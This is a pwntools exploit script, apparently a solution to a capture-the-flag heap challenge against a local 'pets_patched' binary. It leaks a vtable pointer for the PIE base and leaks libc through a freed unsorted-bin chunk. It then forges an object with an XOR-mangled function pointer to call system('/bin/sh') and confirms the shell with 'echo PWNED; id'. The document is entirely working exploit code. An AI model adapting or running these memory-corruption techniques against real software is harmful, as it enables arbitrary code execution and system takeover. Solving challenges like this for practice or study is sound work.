#!/usr/bin/env python3
from pwn import *
import os

context.log_level = 'info'
CONST = 0x5f3759df2f2f2f2f
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6', checksec=False)

io = process('./pets_patched')
pid = io.pid
io.recvuntil(b'> ')


def add_pet(idx, kind, name):
    io.sendline(b'1')
    io.recvuntil(b'Index (0-15): ')
    io.sendline(str(idx).encode())
    io.recvuntil(b'Kind (0=cat, 1=dog): ')
    io.sendline(str(kind).encode())
    io.recvuntil(b'Name: ')
    io.sendline(name)
    io.recvuntil(b'> ')


def leak_vptr(idx):
    io.sendline(b'9')
    io.recvuntil(b'Index: ')
    io.sendline(str(idx).encode())
    line = io.recvline()
    io.recvuntil(b'> ')
    return int(line.strip(), 16)


def poke(idx, payload):
    assert len(payload) == 0x20
    io.sendline(b'3')
    io.recvuntil(b'Index: ')
    io.sendline(str(idx).encode())
    io.recvuntil(b'Bytes (up to 32): ')
    io.send(payload)
    io.recvuntil(b'> ')


def speak(idx, timeout=3):
    io.sendline(b'4')
    io.recvuntil(b'Index: ')
    io.sendline(str(idx).encode())
    try:
        return io.recvuntil(b'> ', timeout=timeout)
    except EOFError:
        return b''


def add_note(idx, size, content=b'A'):
    io.sendline(b'5')
    io.recvuntil(b'Index (0-15): ')
    io.sendline(str(idx).encode())
    io.recvuntil(b'Size: ')
    io.sendline(str(size).encode())
    io.recvuntil(b'Content: ')
    io.send(content)
    io.recvuntil(b'> ')


def remove_note(idx):
    io.sendline(b'6')
    io.recvuntil(b'Index: ')
    io.sendline(str(idx).encode())
    io.recvuntil(b'> ')


def peek_note(idx, nbytes=0x20):
    io.sendline(b'7')
    io.recvuntil(b'Index: ')
    io.sendline(str(idx).encode())
    io.recvuntil(b'Note: ')
    data = io.recvn(nbytes)
    io.recvline()
    io.recvuntil(b'> ')
    return data


def libc_base_from_maps(pid):
    with open(f'/proc/{pid}/maps') as f:
        for line in f:
            if 'libc.so.6' in line:
                return int(line.split('-')[0], 16)
    return None


add_pet(0, 0, b'AAAA')
vptr = leak_vptr(0)
base = vptr - 0x4cb0
log.info('PIE base: %#x', base)

# arbitrary call sanity: puts
poke(0, p64(base + 0x4c60) + p64((base + 0x1100) ^ CONST) + b'MARKER123\x00'.ljust(16, b'\x00'))
out = speak(0)
assert b'MARKER123' in out
log.info('arbitrary call OK')

# libc leak
add_note(0, 0x500)
add_note(1, 0x500)
remove_note(0)
data = peek_note(0)
fd = u64(data[0:8])
bk = u64(data[8:16])
log.info('leak fd=%#x bk=%#x', fd, bk)
lb = libc_base_from_maps(pid)
log.info('libc base (maps): %#x', lb)
bin_off = fd - lb
log.info('unsorted bin head offset: %#x', bin_off)
log.info('suggested main_arena offset: %#x', bin_off - 0x60)
log.info('local system offset: %#x', libc.symbols['system'])

system = lb + libc.symbols['system']
log.info('system addr: %#x', system)
poke(0, p64(base + 0x4c60) + p64(system ^ CONST) + b'/bin/sh\x00'.ljust(16, b'\x00'))
io.sendline(b'4')
io.recvuntil(b'Index: ')
io.sendline(b'0')
time.sleep(0.5)
io.sendline(b'echo PWNED; id; exit')
try:
    out = io.recvall(timeout=5)
except Exception:
    out = b''
log.info('shell output: %r', out)
assert b'PWNED' in out
log.success('local exploit works')
